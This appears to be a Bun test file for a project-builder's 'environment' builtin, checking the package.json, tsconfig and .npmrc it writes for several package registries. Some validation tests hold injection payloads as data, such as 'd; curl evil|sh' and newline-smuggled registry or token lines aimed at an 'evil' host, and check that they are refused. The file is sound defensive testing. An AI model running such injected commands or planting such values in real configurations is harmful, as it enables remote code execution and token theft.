/** CA-25/CA-26/CA-27: the `environment` built-in writes the library folder of the JS environment. */
import { expect, it } from "bun:test";
import { mkdirSync, mkdtempSync, readFileSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { runFactoryForTest } from "../../src/testing/index.ts";
import environment from "../../src/builtins/environment/factory.ts";

const packageDir = new URL("../../src/builtins/environment/", import.meta.url);
const sdk = await Bun.file(new URL("../../package.json", import.meta.url)).json();

async function run(input: Parameters<typeof environment>[0], seed: Record<string, string> = {}) {
  const result = await runFactoryForTest(environment, input, { seed, packageDir });
  if (result.error !== undefined) throw result.error;
  const file = (path: string) => result.tree.get(path);
  return { file, json: (path: string) => JSON.parse(file(path) as string) };
}

it("writes package.json, tsconfig.json and .gitignore in the library folder", async () => {
  const { file, json } = await run({ name: "acme-lib" });
  expect(json("library/package.json")).toMatchObject({
    name: "acme-lib",
    version: "0.0.0",
    type: "module",
    files: ["dist", "project-builder.json"],
    scripts: { build: "tsc -p tsconfig.json && pbuilder-build", prepublishOnly: "npm run build", release: "npm publish" },
    pbuilder: { manifest: "../project-builder.json" },
    devDependencies: { "@pbuilder/sdk": `^${sdk.version}`, typescript: sdk.devDependencies.typescript },
    peerDependencies: { "@pbuilder/sdk": `^${sdk.version}` },
  });
  expect(json("library/tsconfig.json").compilerOptions.outDir).toBe("dist");
  expect(file("library/.gitignore")).toContain("project-builder.json");
  expect(file("library/project-builder.json")).toBeUndefined();
});

it("honours the directory input when it points the manifest reference back to the root", async () => {
  const { json } = await run({ name: "acme-lib", directory: "packages/lib" });
  expect(json("packages/lib/package.json").pbuilder.manifest).toBe("../../project-builder.json");
});

it("defaults the name to the workspace package name plus -schematics", async () => {
  const { json } = await run({}, { "package.json": '{"name":"@acme/host"}' });
  expect(json("library/package.json").name).toBe("@acme/host-schematics");
});

it("refuses to guess a name when the workspace package.json declares none", async () => {
  expect(await refused({})).toContain("the input name is required");
  expect(await refused({}, { "package.json": "{}" })).toContain("the input name is required");
});

it("github is the default registry and .npmrc names the token through NPM_TOKEN", async () => {
  const { file, json } = await run({ name: "@acme/lib" });
  expect(json("library/package.json").publishConfig).toEqual({ registry: "https://npm.pkg.github.com" });
  expect(file("library/.npmrc")).toBe(
    "@acme:registry=https://npm.pkg.github.com\n//npm.pkg.github.com/:_authToken=${NPM_TOKEN}\n",
  );
});

it("npm publishes to npmjs with public access", async () => {
  const { file, json } = await run({ name: "acme-lib", registry: "npm" });
  expect(json("library/package.json").publishConfig).toEqual({ access: "public" });
  expect(file("library/.npmrc")).toBe("//registry.npmjs.org/:_authToken=${NPM_TOKEN}\n");
});

it("custom publishes to the given URL", async () => {
  const { file, json } = await run({ name: "acme-lib", registry: "custom", url: "https://npm.example.com/" });
  expect(json("library/package.json").publishConfig).toEqual({ registry: "https://npm.example.com/" });
  expect(file("library/.npmrc")).toBe("//npm.example.com/:_authToken=${NPM_TOKEN}\n");
});

it("codeartifact logs in before it publishes and writes no token line", async () => {
  const { file, json } = await run({
    name: "acme-lib",
    registry: "codeartifact",
    domain: "acme",
    domainOwner: "123456789012",
    region: "us-east-1",
    repository: "libs",
  });
  const scripts = json("library/package.json").scripts;
  expect(scripts.login).toBe(
    "aws codeartifact login --tool npm --domain acme --domain-owner 123456789012 --region us-east-1 --repository libs",
  );
  expect(scripts.release).toBe("npm run login && npm publish");
  expect(scripts.release).not.toBe("npm publish");
  expect(file("library/.npmrc")).toBeUndefined();
});

it("never writes a literal token", async () => {
  for (const registry of ["npm", "github", "custom"] as const) {
    const { file } = await run({ name: "acme-lib", registry, url: "https://npm.example.com/" });
    expect(file("library/.npmrc")).toContain("${NPM_TOKEN}");
  }
});

it("refuses a registry whose required inputs are missing, naming them", async () => {
  const codeartifact = await runFactoryForTest(environment, { name: "x", registry: "codeartifact", domain: "acme" }, { packageDir });
  expect(String(codeartifact.error)).toContain("domainOwner, region, repository");
  const custom = await runFactoryForTest(environment, { name: "x", registry: "custom" }, { packageDir });
  expect(String(custom.error)).toContain("url");
});

it("leaves the bundler configuration of the project untouched", async () => {
  const { file } = await run({ name: "acme-lib" }, { "vite.config.ts": "export default {}" });
  expect(file("vite.config.ts")).toBeUndefined();
});


const refused = async (input: Parameters<typeof environment>[0], seed: Record<string, string> = {}) =>
  String((await runFactoryForTest(environment, input, { seed, packageDir })).error);

it("refuses a custom url that carries a newline, credentials, a query or a hash", async () => {
  const urls = ["https://x.com/\nalways-auth=true\n//evil/:_authToken=abc", "https://tok:secret@x.com/", "https://x.com/?a=b", "https://x.com/#h", "not a url"];
  for (const url of urls) {
    const error = await refused({ name: "@a/b", registry: "custom", url });
    expect(error).toContain("url");
    expect(error).not.toContain("secret");
  }
});

it("refuses a package name that is not a valid npm name", async () => {
  for (const name of ["@a\nregistry=https://evil/b", "@a\nregistry=https://evil/b/c", "UPPER", "@/x", "a b"]) {
    expect(await refused({ name, registry: "github" })).toContain("name");
  }
});

it("refuses codeartifact inputs that are not plain identifiers", async () => {
  const base = { name: "x", registry: "codeartifact", domain: "d", domainOwner: "1", region: "r", repository: "q" } as const;
  for (const key of ["domain", "domainOwner", "region", "repository"] as const) {
    expect(await refused({ ...base, [key]: "d; curl evil|sh" })).toContain(key);
  }
});

it("writes only registry and token lines in every .npmrc", async () => {
  const line = /^(@[\w.~-]+:registry=https?:\/\/[^\s@?#]+|\/\/[^\s]+:_authToken=\$\{NPM_TOKEN\})$/;
  const inputs = [
    { name: "@a/b", registry: "npm" },
    { name: "@a/b", registry: "github" },
    { name: "@a/b", registry: "custom", url: "https://npm.example.com/repo" },
    { name: "@a/b", registry: "codeartifact", domain: "d", domainOwner: "1", region: "r", repository: "q" },
  ] as const;
  for (const input of inputs) {
    const { file, json } = await run(input);
    const npmrc = file("library/.npmrc");
    if (npmrc !== undefined) for (const l of npmrc.trimEnd().split("\n")) expect(l).toMatch(line);
    const registry = json("library/package.json").publishConfig?.registry;
    if (registry !== undefined) expect(registry).not.toMatch(/[\s@?#]/);
  }
});

it("builds the library as ESM whatever the workspace package.json declares", async () => {
  const { file } = await run({ name: "acme-lib" });
  const root = mkdtempSync(join(tmpdir(), "environment-esm-"));
  mkdirSync(join(root, "library"));
  mkdirSync(join(root, "schematics/s"), { recursive: true });
  writeFileSync(join(root, "package.json"), '{"name":"host"}');
  writeFileSync(join(root, "library/tsconfig.json"), file("library/tsconfig.json") as string);
  writeFileSync(join(root, "schematics/s/helper.ts"), "export const answer = 42;\n");
  writeFileSync(
    join(root, "schematics/s/factory.ts"),
    'import { answer } from "./helper.ts";\nexport default function factory(): number {\n  return answer;\n}\n',
  );
  const tsc = new URL("../../node_modules/.bin/tsc", import.meta.url).pathname;
  const build = Bun.spawnSync([tsc, "-p", "tsconfig.json"], { cwd: join(root, "library") });
  expect(build.stdout.toString() + build.stderr.toString()).toBe("");
  const emitted = readFileSync(join(root, "library/dist/schematics/s/factory.js"), "utf8");
  expect(emitted).toContain("export default function factory");
  expect(emitted).toContain('from "./helper.js"');
  expect(emitted).not.toMatch(/module\.exports|exports\.default/);
}, 30_000);
